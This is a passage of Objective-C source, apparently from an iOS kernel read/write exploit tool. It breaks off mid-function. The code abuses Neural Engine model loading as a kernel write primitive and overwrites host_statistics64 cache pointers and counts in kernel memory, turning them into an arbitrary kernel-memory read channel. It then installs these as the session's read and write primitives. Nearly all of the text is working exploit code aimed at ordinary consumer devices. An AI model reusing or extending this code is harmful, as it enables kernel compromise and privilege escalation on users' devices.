#import "krw_internal.h"
#import "krw_ext.h"

#import <mach/mach.h>
#import <mach/mach_host.h>
#import <mach/mach_time.h>
#import <string.h>
#import <unistd.h>

/* iOS 27 host_statistics64 uses the 0x68-word layout; older Xcode SDK
 * headers describe the pre-27 vm_statistics64 size.  The code only treats it
 * as an opaque copyout buffer, so pin the count to the target value. */
#undef HOST_VM_INFO64_COUNT
#define HOST_VM_INFO64_COUNT ((mach_msg_type_number_t)0x68)

static NSString *const KRWBulkErrorDomain = @"com.0xjohnny.krw";
static const uint64_t kBulkPageSize = 0x4000ULL;
static const NSUInteger kBulkPrimeCalls = 16;
static const NSUInteger kBulkWindowLimit = 262144;
static const NSUInteger kBulkPollLimit = 524288;
static const uint64_t kBulkSessionLimitMilliseconds =
    30ULL * 60ULL * 1000ULL;
static const uint64_t kBulkVisibilityWaitMilliseconds = 3000ULL;
static const useconds_t kBulkGateGraceMicroseconds = 1000;
#if !KRW_SETUP_ONLY
static const size_t kObservedWriteBufferLimit = 1U << 20;
#endif

_Static_assert(HOST_VM_INFO64_COUNT == 0x68,
               "24B156 HOST_VM_INFO64 count changed");

static BOOL BulkUsesComposedExactWrite(const KRWTarget *target) {
    return target && target->transientZeroWrite;
}

static uint64_t BulkElapsedMilliseconds(uint64_t startTicks) {
    if (!startTicks) return 0;
    static mach_timebase_info_data_t timebase;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        mach_timebase_info(&timebase);
    });
    uint64_t elapsedTicks = mach_absolute_time() - startTicks;
    __uint128_t nanoseconds = (__uint128_t)elapsedTicks * timebase.numer /
        timebase.denom;
    return (uint64_t)(nanoseconds / 1000000ULL);
}

// Each poll reuses caller-provided storage and does not allocate. Repeated ANE
// model creation can damage the app heap while the trigger is active, so an
// NSData creation at this point can abort the process. The caller owns `out`,
// which holds exactly `expectedCount` 32-bit words for one kernel copyout.
static kern_return_t BulkHostStatisticsFill(
    host_flavor_t flavor, mach_msg_type_number_t expectedCount,
    NSUInteger calls, uint32_t *out,
    mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > HOST_VM_INFO64_COUNT) {
        return KERN_FAILURE;
    }
    if (calls == 0) calls = 1;
    kern_return_t result = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger index = 0; index < calls; ++index) {
        memset(out, 0, (size_t)expectedCount * sizeof(uint32_t));
        count = expectedCount;
        result = host_statistics64(mach_host_self(), flavor,
                                   (host_info64_t)out, &count);
        if (result != KERN_SUCCESS || count != expectedCount) break;
    }
    if (lastCount) *lastCount = count;
    return result;
}

static NSData *BulkHostStatisticsCacheCopy(
    host_flavor_t flavor, mach_msg_type_number_t expectedCount,
    NSUInteger calls, kern_return_t *lastReturn,
    mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > HOST_VM_INFO64_COUNT) return nil;
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = 0;
    kern_return_t result = BulkHostStatisticsFill(
        flavor, expectedCount, calls, words, &count);
    if (lastReturn) *lastReturn = result;
    if (lastCount) *lastCount = count;
    if (result != KERN_SUCCESS || count != expectedCount) return nil;
    return [NSData dataWithBytes:words
                         length:(NSUInteger)expectedCount * sizeof(uint32_t)];
}

@interface KRWContext (BulkSessionPrivate)
- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error;
#if !KRW_SETUP_ONLY
- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error;
#endif
- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         error:(NSError **)error;
- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error;
- (BOOL)copyBulkReadAckWords:(uint32_t *)words error:(NSError **)error;
- (BOOL)observePrimaryCacheCount:(uint32_t *)countOut
                           error:(NSError **)error;
- (BOOL)waitForPrimaryCacheCount:(uint32_t)expected
                           error:(NSError **)error;
- (BOOL)closePrimaryCacheCountGate:(NSError **)error;
- (BOOL)openPrimaryCacheCountGate:(NSError **)error;
- (BOOL)waitForHostStatsFlavor:(host_flavor_t)flavor
                    inputCount:(mach_msg_type_number_t)inputCount
                 returnedCount:(mach_msg_type_number_t)expected
                         label:(NSString *)label
                         error:(NSError **)error;
- (BOOL)probeHostStatsFlavor:(host_flavor_t)flavor
                  inputCount:(mach_msg_type_number_t)inputCount
               returnedCount:(mach_msg_type_number_t)expected;
- (BOOL)repairHostStatsCountForControl:(uint64_t)control
                             dataField:(uint64_t)dataValue
                                flavor:(host_flavor_t)flavor
                            inputCount:(mach_msg_type_number_t)count
                                 label:(NSString *)label
                                 error:(NSError **)error;
- (BOOL)closeAckCacheCountGate:(NSError **)error;
- (BOOL)openAckCacheCountGate:(NSError **)error;
- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             error:(NSError **)error;
#if !KRW_SETUP_ONLY
- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       error:(NSError **)error;
#endif
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result;
- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error;
@end

static BOOL KRWBulkRead(KRWContext *context, uint64_t address,
                        void *output, size_t size, NSError **error) {
    return [context bulkReadAtAddress:address output:output size:size
                                error:error];
}

static BOOL KRWSessionWrite(KRWContext *context, uint64_t address,
                            const void *input, size_t size, NSError **error) {
#if KRW_SETUP_ONLY
    return [context aneWriteAtAddress:address input:input size:size
                                error:error];
#else
    return [context observedWriteBufferAtAddress:address input:input size:size
                                           error:error];
#endif
}

@implementation KRWContext (BulkSession)

#pragma mark - Acknowledged bulk cache session

- (BOOL)isBulkReadSessionActive {
    return _bulk.active;
}

- (BOOL)beginBulkReadSessionWithError:(NSError **)error {
    if (_bulk.active) {
        return [self fail:@"a bulk kernel read session is already open"
                         code:84 error:error];
    }
    if (!self.ready) {
        return [self fail:@"bulk session requires initialized kernel I/O"
                         code:84 error:error];
    }

    uint64_t control = 0;
    uint64_t originalData = 0;
    uint64_t ackControl = 0;
    uint64_t ackOriginalData = 0;
    uint64_t primaryPointerField = 0;
    uint64_t imageEnd = 0;
    uint64_t originalEnd = 0;
    uint64_t ackOriginalEnd = 0;
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    const size_t ackWindowSize =
        (size_t)_target.bulkReadAckCount * sizeof(uint32_t);
    if (_target.bulkReadControlBase == 0 ||
        _target.bulkReadDataBase == 0 ||
        _target.bulkReadFlavor == 0 ||
        _target.bulkReadCount == 0 ||
        _target.bulkReadAckControlBase == 0 ||
        _target.bulkReadAckDataBase == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0 ||
        _target.bulkReadCount > HOST_VM_INFO64_COUNT ||
        _target.bulkReadAckCount > HOST_VM_INFO64_COUNT ||
        windowSize != 16 || ackWindowSize < sizeof(uint64_t) ||
        ackWindowSize > kBulkPageSize ||
        __builtin_add_overflow(_target.bulkReadControlBase,
                               self.slide, &control) ||
        __builtin_add_overflow(_target.bulkReadDataBase,
                               self.slide, &originalData) ||
        __builtin_add_overflow(_target.bulkReadAckControlBase,
                               self.slide, &ackControl) ||
        __builtin_add_overflow(_target.bulkReadAckDataBase,
                               self.slide, &ackOriginalData) ||
        __builtin_add_overflow(control, 0x18ULL, &primaryPointerField) ||
        __builtin_add_overflow(self.runtimeKernelBase, _target.imageSize,
                               &imageEnd) ||
        __builtin_add_overflow(originalData, windowSize, &originalEnd) ||
        __builtin_add_overflow(ackOriginalData, ackWindowSize,
                               &ackOriginalEnd) ||
        control < self.runtimeKernelBase || control + 0x28 > imageEnd ||
        originalData < self.runtimeKernelBase || originalEnd > imageEnd ||
        ackControl < self.runtimeKernelBase || ackControl + 0x28 > imageEnd ||
        ackOriginalData < self.runtimeKernelBase || ackOriginalEnd > imageEnd ||
        ackControl == control || ackOriginalData == originalData ||
        primaryPointerField < self.runtimeKernelBase ||
        primaryPointerField + ackWindowSize > imageEnd) {
        return [self fail:@"bulk cache address invariant failed"
                         code:84 error:error];
    }

    // A crashed/aborted previous session may have left either cache's copyout
    // count at zero.  Repair the count (and make sure the pointer is non-NULL
    // first) before priming; a healthy cache only performs a single probe.
    if (![self repairHostStatsCountForControl:control
                                    dataField:originalData
                                       flavor:_target.bulkReadFlavor
                                   inputCount:_target.bulkReadCount
                                        label:@"primary cache"
                                        error:error]) return NO;
    if (![self repairHostStatsCountForControl:ackControl
                                    dataField:ackOriginalData
                                       flavor:_target.bulkReadAckFlavor
                                   inputCount:_target.bulkReadAckCount
                                        label:@"ack cache"
                                        error:error]) return NO;

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *prime = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount,
        kBulkPrimeCalls, &hostReturn, &hostCount);
    if (!prime || prime.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }
    NSData *ackPrime = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount,
        kBulkPrimeCalls, &hostReturn, &hostCount);
    if (!ackPrime || ackPrime.length != ackWindowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }
    uint64_t ackBaseline = 0;
    if (ackPrime.length >= sizeof(ackBaseline)) {
        memcpy(&ackBaseline, ackPrime.bytes, sizeof(ackBaseline));
    }

    // Publish cleanup state before either record is frozen. A carrier error
    // can still leave its mapped store visible, so teardown must be able to
    // restore a partially configured session.
    memset(&_bulk, 0, sizeof(_bulk));
    _bulk.active = YES;
    _bulk.control = control;
    _bulk.originalData = originalData;
    _bulk.currentData = originalData;
    _bulk.pointerUncertain = NO;
    _bulk.ackControl = ackControl;
    _bulk.ackOriginalData = ackOriginalData;
    _bulk.ackCurrentData = ackOriginalData;
    _bulk.ackPointerUncertain = NO;
    _bulk.ackReady = NO;
    _bulk.primaryCount = _target.bulkReadCount;
    _bulk.primaryCountGateClosed = NO;
    _bulk.ackCount = _target.bulkReadAckCount;
    _bulk.ackCountGateClosed = NO;
    _bulk.lowerRetargetCount = 0;
    _bulk.monotonicRetargetCount = 0;
    _bulk.windowCount = 0;
    _bulk.pointerPollCount = 0;
    _bulk.valuePollCount = 0;
    _bulk.startTicks = mach_absolute_time();

    NSError *ackError = nil;
    BOOL freezeAckLast = [self write64MaxAtAddress:ackControl
                                             value:UINT64_MAX
                                             error:&ackError];
    BOOL freezeAckCurrent = freezeAckLast &&
        [self write64MaxAtAddress:ackControl + 8 value:0x100
                            error:&ackError];
    NSData *ackFrozen = freezeAckCurrent ? BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount) : nil;
    if (!ackFrozen || ackFrozen.length != ackWindowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache freeze failed: %@; "
             "kr=0x%x count=%u cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown", hostReturn,
            hostCount, cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    // [ext] The frozen ack record makes a store observable from user space:
    // measure how long this device's stores take to become visible.
    KRWExtCalibrateStores(self, _target.bulkReadAckFlavor,
                          _target.bulkReadAckCount, ackOriginalData,
                          ackFrozen);

    _bulk.ackPointerUncertain = YES;
    _bulk.ackCurrentData = primaryPointerField;
    KRWModelLoadResult *ackZeroResult = nil;
    KRWModelLoadResult *ackMaxResult = nil;
    BOOL redirected = NO;
    if (BulkUsesComposedExactWrite(&_target)) {
        // Close the ack cache's count gate first.  host_statistics64 copies
        // min(requested, cached count) words from control+0x18, so while the
        // count at control+0x20 is verified zero every concurrent caller of
        // this flavor performs a zero-length copy and can never dereference
        // the transient NULL pointer written by the composed zero+max pair.
        if ([self closeAckCacheCountGate:&ackError]) {
            redirected = [self composedWrite64AtAddress:ackControl + 0x18
                                                   value:primaryPointerField
                                          zeroLoadResult:&ackZeroResult
                                           maxLoadResult:&ackMaxResult
                                                   error:&ackError];
            if (redirected) {
                // A two-map carrier can report completion before its final
                // mapped store is visible.  Keep the count at zero for the
                // measured bound, then release the carrier slots and restore
                // and verify the count.
                if (_target.zeroMapCount == 2) {
                    KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
                }
                [self releaseObservedLoadResult:ackZeroResult];
                [self releaseObservedLoadResult:ackMaxResult];
                ackZeroResult = nil;
                ackMaxResult = nil;
                if (![self openAckCacheCountGate:&ackError]) {
                    redirected = NO;
                }
            }
        }
    } else {
        // Zero-free direct exact write: old and new pointers are both valid.
        redirected = [self write64ExactAtAddress:ackControl + 0x18
                                      value:primaryPointerField
                                      error:&ackError];
    }
    uint64_t observedPointer = 0;
    if (redirected) {
        _bulk.ackPointerUncertain = NO;
        uint64_t pollStart = mach_absolute_time();
        BOOL visible = NO;
        NSError *pollError = nil;
        for (;;) {
            if (![self copyBulkReadAcknowledgedPointer:&observedPointer
                                                 error:&pollError]) {
                ackError = pollError;
                break;
            }
            if (observedPointer == originalData) {
                visible = YES;
                break;
            }
            if (observedPointer != ackBaseline &&
                KRWIsCanonicalKernelAddress(observedPointer)) {
                uint64_t observedEnd = 0;
                if (!__builtin_add_overflow(observedPointer,
                                            (uint64_t)windowSize - 1,
                                            &observedEnd) &&
                    KRWIsCanonicalKernelAddress(observedEnd)) {
                    visible = YES;
                    break;
                }
            }
            if (BulkElapsedMilliseconds(pollStart) >
                kBulkVisibilityWaitMilliseconds) break;
            usleep(1000);
        }
        if (!visible) {
            redirected = NO;
            if (!ackError) {
                ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:
                            @"acknowledgement cache observed %@ instead of %@",
                            KRWHex64(observedPointer), KRWHex64(originalData)]}];
            }
        } else if (observedPointer != originalData) {
            // A previously interrupted session (or a different kernel state)
            // can leave the primary cache pointed somewhere other than the
            // target's data base.  Adopt the observed pointer as this
            // session's baseline: every read retargets it before a copyout
            // and teardown restores this observed value, so nothing depends
            // on the target value matching the live kernel state.
            uint64_t observedEnd = 0;
            BOOL adoptable =
                KRWIsCanonicalKernelAddress(observedPointer) &&
                !__builtin_add_overflow(observedPointer,
                                        (uint64_t)windowSize - 1,
                                        &observedEnd) &&
                KRWIsCanonicalKernelAddress(observedEnd);
            if (adoptable) {
                originalData = observedPointer;
                _bulk.originalData = originalData;
                _bulk.currentData = originalData;
            } else {
                redirected = NO;
                ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:
                            @"acknowledgement cache observed %@ instead of %@",
                            KRWHex64(observedPointer), KRWHex64(originalData)]}];
            }
        }
        if (!redirected && !ackError) {
            ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:
                        @"acknowledgement cache observed %@ instead of %@",
                        KRWHex64(observedPointer), KRWHex64(originalData)]}];
        }
    }
    if (!redirected) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache redirect failed: %@; cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    [self releaseObservedLoadResult:ackZeroResult];
    [self releaseObservedLoadResult:ackMaxResult];
    _bulk.ackReady = YES;

    // The ack cache now points at the primary pointer field, so its 48-byte
    // copyout exposes the primary control record's pointer (word 0..1) and
    // cached count (word 2, control+0x20).  Record the count we must restore
    // before any retarget closes the gate.
    uint32_t observedPrimaryCount = 0;
    NSError *countProbeError = nil;
    if (![self observePrimaryCacheCount:&observedPrimaryCount
                                  error:&countProbeError] ||
        observedPrimaryCount == 0 ||
        observedPrimaryCount > (uint32_t)HOST_VM_INFO64_COUNT) {
        NSError *countCleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&countCleanupError];
        NSString *detail = countProbeError.localizedDescription ?
            countProbeError.localizedDescription :
            [NSString stringWithFormat:@"invalid count %u", observedPrimaryCount];
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache count probe failed: %@; cleanup=%@%@",
            detail, cleaned ? @"succeeded" : @"failed",
            countCleanupError ? [NSString stringWithFormat:@" (%@)",
                countCleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    _bulk.primaryCount = observedPrimaryCount;

    NSError *freezeError = nil;
    BOOL freezeLast = [self write64MaxAtAddress:control
                                          value:UINT64_MAX
                                          error:&freezeError];
    BOOL freezeCurrent = freezeLast &&
        [self write64MaxAtAddress:control + 8 value:0x100
                            error:&freezeError];
    if (!freezeCurrent) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache freeze failed: %@; cleanup=%@%@",
            freezeError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    NSData *frozen = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    if (!frozen || frozen.length != windowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk frozen-cache check failed kr=0x%x count=%u; cleanup=%@%@",
            hostReturn, hostCount, cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    // Socket setup and the demo share this temporary ANE read implementation.
    // Switch the complete function pair once, then restore the direct pair
    // when the session ends. Public reads and writes do not branch on state.
    _primitives = (KRWPrimitivePair){
        .read = KRWBulkRead,
        .write = KRWSessionWrite,
    };
    return YES;
}

- (BOOL)copyBulkReadAckWords:(uint32_t *)words error:(NSError **)error {
    if (!words || !_bulk.active || _bulk.ackControl == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0 ||
        _target.bulkReadAckCount > HOST_VM_INFO64_COUNT) {
        return [self fail:@"bulk acknowledgement requested without a cache"
                         code:85 error:error];
    }
    if (_bulk.pointerPollCount >= kBulkPollLimit) {
        return [self fail:@"bulk acknowledgement poll limit reached"
                         code:85 error:error];
    }
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    kern_return_t result = BulkHostStatisticsFill(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        words, &hostCount);
    ++_bulk.pointerPollCount;
    if (result != KERN_SUCCESS || hostCount != _target.bulkReadAckCount) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement copy failed kr=0x%x count=%u",
            result, hostCount] code:85 error:error];
    }
    return YES;
}

- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error {
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    if (![self copyBulkReadAckWords:words error:error]) return NO;
    if (value) {
        uint64_t observed = 0;
        memcpy(&observed, words, sizeof(observed));
        *value = observed;
    }
    return YES;
}

- (BOOL)observePrimaryCacheCount:(uint32_t *)countOut
                           error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"primary cache count requested without an acknowledged session"
                         code:91 error:error];
    }
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    if (![self copyBulkReadAckWords:words error:error]) return NO;
    if (countOut) *countOut = words[2];
    return YES;
}

- (BOOL)waitForPrimaryCacheCount:(uint32_t)expected
                           error:(NSError **)error {
    uint64_t start = mach_absolute_time();
    uint32_t observed = 0;
    for (;;) {
        NSError *pollError = nil;
        if (![self observePrimaryCacheCount:&observed error:&pollError]) {
            return [self fail:[NSString stringWithFormat:
                @"primary cache count observation failed: %@",
                pollError.localizedDescription ?: @"unknown"]
                         code:91 error:error];
        }
        if (observed == expected) return YES;
        if (BulkElapsedMilliseconds(start) >
            kBulkVisibilityWaitMilliseconds) break;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"primary cache count gate timed out wanted=%u observed=%u",
        expected, observed] code:91 error:error];
}

- (BOOL)closePrimaryCacheCountGate:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"primary cache count gate requires an acknowledged session"
                         code:91 error:error];
    }
    if (_bulk.primaryCountGateClosed) {
        if ([self waitForPrimaryCacheCount:0 error:nil]) return YES;
        return [self fail:@"primary cache count gate did not remain closed"
                         code:91 error:error];
    }
    KRWModelLoadResult *zeroResult = nil;
    if (![self zero64AtAddress:_bulk.control + 0x20
                    loadResult:&zeroResult error:error]) return NO;
    _bulk.primaryCountGateClosed = YES;
    if (![self waitForPrimaryCacheCount:0 error:error]) return NO;
    // The zero store is visible; release its carrier slot immediately.
    [self releaseObservedLoadResult:zeroResult];
    // Let any host_statistics64 caller that already loaded the old count
    // finish its short count->pointer sequence before the pointer is cleared.
    usleep(kBulkGateGraceMicroseconds);
    return YES;
}

- (BOOL)openPrimaryCacheCountGate:(NSError **)error {
    if (!_bulk.primaryCountGateClosed) return YES;
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"primary cache count gate open requires an acknowledged session"
                         code:91 error:error];
    }
    uint32_t restore = _bulk.primaryCount ?
        _bulk.primaryCount : _target.bulkReadCount;
    KRWModelLoadResult *maxResult = nil;
    NSError *writeError = nil;
    BOOL wrote = [self write64MaxAtAddress:_bulk.control + 0x20
                                     value:(uint64_t)restore
                                loadResult:&maxResult
                                     error:&writeError];
    if (!wrote) {
        // A transient ANE model-creation/load hiccup can be retried; an
        // admission failure (pending unload high-water or failed unloads) is
        // left to the caller so we do not stall behind the 30 s timeout.
        NSString *description = writeError.localizedDescription ?: @"";
        if ([description rangeOfString:@"admission"
                               options:NSCaseInsensitiveSearch].location ==
            NSNotFound) {
            usleep(150 * 1000);
            writeError = nil;
            maxResult = nil;
            wrote = [self write64MaxAtAddress:_bulk.control + 0x20
                                         value:(uint64_t)restore
                                    loadResult:&maxResult
                                         error:&writeError];
        }
    }
    if (!wrote) {
        return [self fail:[NSString stringWithFormat:
            @"primary cache count gate restore failed: %@",
            writeError.localizedDescription ?: @"unknown"]
                         code:91 error:error];
    }
    NSError *waitError = nil;
    if (![self waitForPrimaryCacheCount:restore error:&waitError]) {
        return [self fail:[NSString stringWithFormat:
            @"primary cache count gate restore not visible: %@",
            waitError.localizedDescription ?: @"unknown"]
                         code:91 error:error];
    }
    [self releaseObservedLoadResult:maxResult];
    _bulk.primaryCountGateClosed = NO;
    return YES;
}

- (BOOL)probeHostStatsFlavor:(host_flavor_t)flavor
                  inputCount:(mach_msg_type_number_t)inputCount
               returnedCount:(mach_msg_type_number_t)expected {
    if (inputCount == 0 || inputCount > HOST_VM_INFO64_COUNT) return NO;
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = inputCount;
    kern_return_t result = host_statistics64(
        mach_host_self(), flavor, (host_info64_t)words, &count);
    return result == KERN_SUCCESS && count == expected;
}

/* A previous session that hit an unrecoverable carrier error can leave the
 * cached copyout count at zero (or any smaller value).  Every later
 * host_statistics64 call then returns count 0 and the bulk session can never
 * prime.  Repair it before priming:
 *   1. raise the data pointer with a monotonic max write to the layout's
 *      canonical backing store (a no-op if the current pointer is already
 *      larger, e.g. a tagged kernel window left by the failed read); this
 *      guarantees the pointer is non-NULL before any count is exposed;
 *   2. wait the two-map carrier visibility bound;
 *   3. raise the count with a max write and poll until the flavor reports it.
 * A healthy cache passes the initial probe and skips all writes. */
- (BOOL)repairHostStatsCountForControl:(uint64_t)control
                             dataField:(uint64_t)dataValue
                                flavor:(host_flavor_t)flavor
                            inputCount:(mach_msg_type_number_t)count
                                 label:(NSString *)label
                                 error:(NSError **)error {
    if (count == 0 || count > HOST_VM_INFO64_COUNT) {
        return [self fail:[NSString stringWithFormat:
            @"%@ recovery count invalid", label] code:93 error:error];
    }
    if ([self probeHostStatsFlavor:flavor inputCount:count
                       returnedCount:count]) {
        return YES;
    }
    KRWModelLoadResult *pointerResult = nil;
    NSError *writeError = nil;
    if (![self write64MaxAtAddress:control + 0x18
                             value:dataValue loadResult:&pointerResult
                             error:&writeError]) {
        return [self fail:[NSString stringWithFormat:
            @"%@ count-gate recovery pointer write failed: %@", label,
            writeError.localizedDescription ?: @"unknown"]
                         code:93 error:error];
    }
    if (_target.zeroMapCount == 2) {
        KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
    } else {
        usleep(50 * 1000);
    }
    [self releaseObservedLoadResult:pointerResult];

    KRWModelLoadResult *countResult = nil;
    writeError = nil;
    if (![self write64MaxAtAddress:control + 0x20
                             value:(uint64_t)count loadResult:&countResult
                             error:&writeError]) {
        return [self fail:[NSString stringWithFormat:
            @"%@ count-gate recovery count write failed: %@", label,
            writeError.localizedDescription ?: @"unknown"]
                         code:93 error:error];
    }
    NSError *waitError = nil;
    if (![self waitForHostStatsFlavor:flavor inputCount:count
                        returnedCount:count label:label error:&waitError]) {
        if (_target.zeroMapCount == 2) {
            KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
            if ([self waitForHostStatsFlavor:flavor inputCount:count
                               returnedCount:count label:label
                                       error:&waitError]) {
                [self releaseObservedLoadResult:countResult];
                [self emit:[NSString stringWithFormat:
                    @"KRW bulk cache recovered %@ count=%u", label, count]];
                return YES;
            }
        }
        return [self fail:[NSString stringWithFormat:
            @"%@ count-gate recovery count not visible: %@", label,
            waitError.localizedDescription ?: @"unknown"]
                         code:93 error:error];
    }
    [self releaseObservedLoadResult:countResult];
    [self emit:[NSString stringWithFormat:
        @"KRW bulk cache recovered %@ count=%u", label, count]];
    return YES;
}

- (BOOL)waitForHostStatsFlavor:(host_flavor_t)flavor
                    inputCount:(mach_msg_type_number_t)inputCount
                 returnedCount:(mach_msg_type_number_t)expected
                         label:(NSString *)label
                         error:(NSError **)error {
    if (inputCount == 0 || inputCount > HOST_VM_INFO64_COUNT) {
        return [self fail:@"host statistics probe count invalid"
                         code:92 error:error];
    }
    uint64_t start = mach_absolute_time();
    mach_msg_type_number_t observed = inputCount;
    for (;;) {
        uint32_t words[HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t count = inputCount;
        kern_return_t result = host_statistics64(
            mach_host_self(), flavor, (host_info64_t)words, &count);
        observed = count;
        if (result == KERN_SUCCESS && count == expected) return YES;
        if (BulkElapsedMilliseconds(start) >
            kBulkVisibilityWaitMilliseconds) break;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"%@ timed out wanted=%u observed=%u", label,
        expected, observed] code:92 error:error];
}

- (BOOL)closeAckCacheCountGate:(NSError **)error {
    if (_bulk.ackControl == 0 || _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0) {
        return [self fail:@"ack cache count gate requested without a cache"
                         code:92 error:error];
    }
    if (_bulk.ackCountGateClosed) {
        if ([self waitForHostStatsFlavor:_target.bulkReadAckFlavor
                              inputCount:_target.bulkReadAckCount
                           returnedCount:0
                                   label:@"ack cache count gate"
                                   error:nil]) return YES;
        return [self fail:@"ack cache count gate did not remain closed"
                         code:92 error:error];
    }
    KRWModelLoadResult *zeroResult = nil;
    if (![self zero64AtAddress:_bulk.ackControl + 0x20
                    loadResult:&zeroResult error:error]) return NO;
    _bulk.ackCountGateClosed = YES;
    NSError *waitError = nil;
    BOOL observedZero = [self waitForHostStatsFlavor:_target.bulkReadAckFlavor
                                          inputCount:_target.bulkReadAckCount
                                       returnedCount:0
                                               label:@"ack cache count gate"
                                               error:&waitError];
    if (!observedZero) {
        // The two-map carrier can report completion before its mapped zero is
        // visible.  Hold the gate closed for the measured visibility bound.
        if (_target.zeroMapCount == 2) KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
        else usleep(50 * 1000);
    }
    [self releaseObservedLoadResult:zeroResult];
    usleep(kBulkGateGraceMicroseconds);
    return YES;
}

- (BOOL)openAckCacheCountGate:(NSError **)error {
    if (!_bulk.ackCountGateClosed) return YES;
    if (_bulk.ackControl == 0) {
        return [self fail:@"ack cache count gate open without a cache"
                         code:92 error:error];
    }
    uint32_t restore = _bulk.ackCount ?
        _bulk.ackCount : _target.bulkReadAckCount;
    KRWModelLoadResult *maxResult = nil;
    NSError *writeError = nil;
    BOOL wrote = [self write64MaxAtAddress:_bulk.ackControl + 0x20
                                     value:(uint64_t)restore
                                loadResult:&maxResult
                                     error:&writeError];
    if (!wrote) {
        NSString *description = writeError.localizedDescription ?: @"";
        if ([description rangeOfString:@"admission"
                               options:NSCaseInsensitiveSearch].location ==
            NSNotFound) {
            usleep(150 * 1000);
            writeError = nil;
            maxResult = nil;
            wrote = [self write64MaxAtAddress:_bulk.ackControl + 0x20
                                         value:(uint64_t)restore
                                    loadResult:&maxResult
                                         error:&writeError];
        }
    }
    if (!wrote) {
